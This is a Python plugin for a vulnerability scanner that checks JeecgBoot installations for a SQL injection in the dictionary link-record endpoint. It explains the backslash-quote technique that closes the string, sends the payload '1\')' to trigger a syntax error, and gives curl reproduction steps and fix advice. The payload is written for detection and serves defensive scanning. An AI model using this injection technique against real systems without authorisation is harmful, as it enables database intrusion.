# -*- coding: utf-8 -*-
"""CVE-2026-144887：JeecgBoot 字典关联查询 SQL 注入（keyValues）

漏洞
====
JeecgBoot ≤3.9.5 的 `GET /sys/dict/queryTableDataForLinkRecord` 把 `keyValues`
仅做单引号翻倍后拼接进 `IN ('...')`，未使用参数绑定。MySQL 把反斜杠当转义符，
而 Java 层只替换单引号，构造 `1\\')` 可闭合字符串并注入任意 SQL（只读查询路径）。
修复版（3.9.6+）改为 `#{}` 参数绑定。

检测方式（只读、无副作用）
==========================
1. 先发基线请求（keyValues=1），确认接口可达且返回业务 JSON；
2. 再发 `keyValues=1\\')`：漏洞版会在 MySQL 侧产生语法错误，响应出现
   SQLSyntaxErrorException / BadSqlGrammarException 等 SQL 错误特征；
   修复版把它当普通字符串参数，返回正常（通常空结果）。
3. 不做 UNION/SLEEP/写操作；只制造一次 SQL 语法错误。

鉴权：接口通常需要登录。未登录返回 401/403 时，使用 --surface-account 提供的
低权账号登录（POST /sys/login 取 token）后再测；无账号则 UNKNOWN（不判 SAFE）。
"""

from __future__ import annotations

import json

from common.models import STATUS_CONFIRMED, STATUS_SAFE, STATUS_UNKNOWN, ScanResult, UnknownReason
from core.http import join_url
from core.lowpriv import resolve_surface_account
from lib.colors import no, ok
from lib.output import emit
from plugins.base import PluginBase

ENDPOINT = "/sys/dict/queryTableDataForLinkRecord"
PREFIXES = ("/jeecg-boot", "")
# 只读查询参数：sys_dict 是字典表，通常在白名单内；不涉及敏感表
BASE_PARAMS = {
    "tableName": "sys_dict",
    "showFields": "dict_code,dict_name",
    "valueField": "dict_code",
    "keyValues": "1",
    "pageNo": "1",
    "pageSize": "1",
}
# 仅闭合字符串，制造 SQL 语法错误；不执行任何写操作
INJECT_PARAMS = dict(BASE_PARAMS, keyValues="1\\')")

SQL_ERROR_MARKERS = (
    "sqlsyntaxerrorexception",
    "badsqlgrammarexception",
    "mysqlsyntaxerrorexception",
    "you have an error in your sql syntax",
    "sql syntax",
    "sqlexception",
    "mybatissystemexception",
    "jdbc.sqlexception",
    "unclosed quotation mark",
)
DENIED_HINTS = ("401", "403", "请登录", "未登录", "没有权限", "unauthorized", "forbidden", "token")


def _parse_json(text):
    try:
        return json.loads(text or "")
    except (ValueError, TypeError):
        return None


def _is_denied(resp) -> bool:
    if getattr(resp, "status_code", 0) in (401, 403):
        return True
    body = _parse_json(getattr(resp, "text", ""))
    if isinstance(body, dict) and body.get("code") in (401, 403):
        return True
    text = (getattr(resp, "text", "") or "").lower()
    return any(h in text for h in DENIED_HINTS)


def _is_business_ok(resp) -> bool:
    if getattr(resp, "status_code", 0) != 200:
        return False
    body = _parse_json(getattr(resp, "text", ""))
    return isinstance(body, dict) and body.get("success") is True


def _looks_sql_error(resp) -> bool:
    text = (getattr(resp, "text", "") or "").lower()
    return any(m in text for m in SQL_ERROR_MARKERS)


def _login_token(session, target: str, username: str, password: str) -> str:
    """JeecgBoot 低权登录：返回 X-Access-Token；失败返回空串。"""
    payload = json.dumps({"username": username, "password": password, "code": "", "checkKey": ""}, ensure_ascii=False)
    for prefix in PREFIXES:
        url = join_url(target, f"{prefix}/sys/login")
        try:
            resp = session.post(url, data=payload, headers={"Content-Type": "application/json"})
        except Exception:
            continue
        body = _parse_json(getattr(resp, "text", ""))
        if not isinstance(body, dict):
            continue
        token = body.get("token")
        if not token and isinstance(body.get("result"), dict):
            token = body["result"].get("token")
        if isinstance(token, str) and token.strip():
            return token.strip()
    return ""


class JeecgDictLinkRecordSqliPlugin(PluginBase):
    name = "JeecgBoot 字典关联查询 SQL 注入"
    cve = "CVE-2026-144887"
    cve_published = "2026-12-04"
    source = "NVD"
    severity = "high"
    category = "vuln"
    affected_versions = "<=3.9.5"
    cvss_vector = "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N"
    compliance = "等保2.0:8.1.3;OWASP:A03:2021"
    vuln_type = "sqli"
    description = (
        "JeecgBoot <=3.9.5 的 /sys/dict/queryTableDataForLinkRecord 将 keyValues 拼接进 SQL "
        "IN 条件（仅转义单引号），可用反斜杠闭合字符串注入只读查询"
    )
    fix = "升级 JeecgBoot 至 3.9.6+；keyValues/keyword 使用参数绑定，禁止拼接 SQL"
    fix_detail = (
        "【升级方案】升级 JeecgBoot 至 3.9.6 或更高版本（SysDictServiceImpl 改为 #{} 参数绑定）\n"
        "【代码修复】queryPageTableWithFields / countTableWithFields 的 keyValues、likeKeyword 改为参数绑定；\n"
        "  禁止反斜杠、# 注释与非法字段名（DictSqlConditionCheckUtil）\n"
        "【WAF 规则】拦截 keyValues 参数中的反斜杠 + 单引号组合\n"
        "【合规】OWASP A03:2021 注入；等保 2.0 8.1.3"
    )
    reproduce = (
        "# 基线（正常查询）：\n"
        'curl -i "http://target/sys/dict/queryTableDataForLinkRecord'
        '?tableName=sys_dict&showFields=dict_code,dict_name&valueField=dict_code&keyValues=1"\n'
        "\n"
        "# 注入探针（仅制造语法错误，不写库）：\n"
        'curl -i "http://target/sys/dict/queryTableDataForLinkRecord'
        "?tableName=sys_dict&showFields=dict_code,dict_name&valueField=dict_code"
        "&keyValues=1%5C')\"\n"
        "# 预期（漏洞版）：响应含 SQLSyntaxErrorException / SQL syntax 错误\n"
        "# 预期（修复版）：keyValues 作为普通字符串，返回正常业务 JSON"
    )

    def verify(self, target, session):
        headers = {}
        last_url = join_url(target, ENDPOINT)
        account = resolve_surface_account(session)

        # 1) 未登录基线：判断是否需要低权会话
        probe = self._probe(session, target, BASE_PARAMS, headers)
        if probe is None:
            # 所有前缀均网络异常
            return ScanResult(
                kind="vuln",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=last_url,
                evidence="候选路径均请求失败，无法判定",
                unknown_reason=UnknownReason.UNREACHABLE.value,
            )
        resp, url = probe
        if _is_denied(resp):
            if not account:
                emit(no("JeecgBoot 字典关联查询 SQL 注入（缺少低权账号）"))
                return ScanResult(
                    kind="vuln",
                    name=self.name,
                    status=STATUS_UNKNOWN,
                    url=url,
                    evidence="接口要求登录；未提供 --surface-account 低权账号，无法安全验证",
                    unknown_reason=UnknownReason.NO_LOWPRIV.value,
                )
            token = _login_token(session, target, account[0], account[1])
            if not token:
                emit(no("JeecgBoot 字典关联查询 SQL 注入（低权登录失败）"))
                return ScanResult(
                    kind="vuln",
                    name=self.name,
                    status=STATUS_UNKNOWN,
                    url=url,
                    evidence="低权账号登录失败，无法验证注入",
                    unknown_reason=UnknownReason.AUTH_WALL.value,
                )
            headers = {"X-Access-Token": token}
            probe = self._probe(session, target, BASE_PARAMS, headers)
            if probe is None:
                return ScanResult(
                    kind="vuln",
                    name=self.name,
                    status=STATUS_UNKNOWN,
                    url=last_url,
                    evidence="带低权会话后仍无法访问接口",
                    unknown_reason=UnknownReason.UNREACHABLE.value,
                )
            resp, url = probe
            if _is_denied(resp):
                return ScanResult(
                    kind="vuln",
                    name=self.name,
                    status=STATUS_UNKNOWN,
                    url=url,
                    evidence="低权账号被拒绝访问该接口，无法验证",
                    unknown_reason=UnknownReason.DENIED.value,
                )

        if not _is_business_ok(resp):
            # 返回 200 但不是业务成功 JSON（可能是登录页/网关页/参数校验）→ 不能判安全
            return ScanResult(
                kind="vuln",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=url,
                evidence=f"基线响应非业务成功 JSON（HTTP {resp.status_code}）：{(resp.text or '')[:160]}",
                unknown_reason=UnknownReason.INSUFFICIENT_EVIDENCE.value,
            )

        # 2) 注入探针：只制造一次 SQL 语法错误
        inject = self._probe(session, target, INJECT_PARAMS, headers)
        if inject is None:
            return ScanResult(
                kind="vuln",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=url,
                evidence="注入探针请求失败（网络异常），无法判定",
                unknown_reason=UnknownReason.UNREACHABLE.value,
            )
        probe_resp, probe_url = inject
        if _looks_sql_error(probe_resp):
            emit(ok("存在 JeecgBoot 字典关联查询 SQL 注入"))
            return ScanResult(
                kind="vuln",
                name=self.name,
                severity=self.severity,
                status=STATUS_CONFIRMED,
                url=probe_url,
                evidence=("keyValues 注入探针触发 SQL 语法错误：" + (probe_resp.text or "")[:220]),
                fix=self.fix,
                extra={
                    "vuln_type": "sqli",
                    "plugin_name": "jeecg_dict_linkrecord_sqli",
                    "cve": self.cve,
                    "authenticated": bool(headers),
                },
            )
        if _is_denied(probe_resp):
            return ScanResult(
                kind="vuln",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=probe_url,
                evidence="注入探针被 401/403 拒绝，无法判定",
                unknown_reason=UnknownReason.DENIED.value,
            )
        if _is_business_ok(probe_resp):
            emit(no("不存在 JeecgBoot 字典关联查询 SQL 注入"))
            return ScanResult(
                kind="vuln",
                name=self.name,
                status=STATUS_SAFE,
                url=probe_url,
                evidence="注入探针被当作普通字符串处理（返回正常业务 JSON，无 SQL 错误），符合修复版行为",
            )
        return ScanResult(
            kind="vuln",
            name=self.name,
            status=STATUS_UNKNOWN,
            url=probe_url,
            evidence=f"注入探针响应形态不明确（HTTP {probe_resp.status_code}），无法判定",
            unknown_reason=UnknownReason.INSUFFICIENT_EVIDENCE.value,
        )

    @staticmethod
    def _probe(session, target: str, params: dict, headers: dict):
        """依次尝试候选前缀，返回 (response, url)；全部网络异常返回 None。

        JeecgBoot 常见部署在 /jeecg-boot 上下文；target 也可能已带该前缀。
        不能“第一个候选 404 就放弃”，否则标准部署下永远 UNKNOWN：
        优先返回 200，其次返回第一个非 404（如 401 鉴权墙），最后才退回 404。
        """
        best = None
        last_error = ""
        for prefix in PREFIXES:
            url = join_url(target, f"{prefix}{ENDPOINT}")
            try:
                resp = session.get(url, params=params, headers=headers or None)
            except Exception as e:  # noqa: BLE001 - 网络异常按候选继续
                last_error = str(e)
                continue
            if resp.status_code == 200:
                return resp, url
            if resp.status_code != 404 and best is None:
                best = (resp, url)
        if best is not None:
            return best
        if last_error:
            return None
        return None
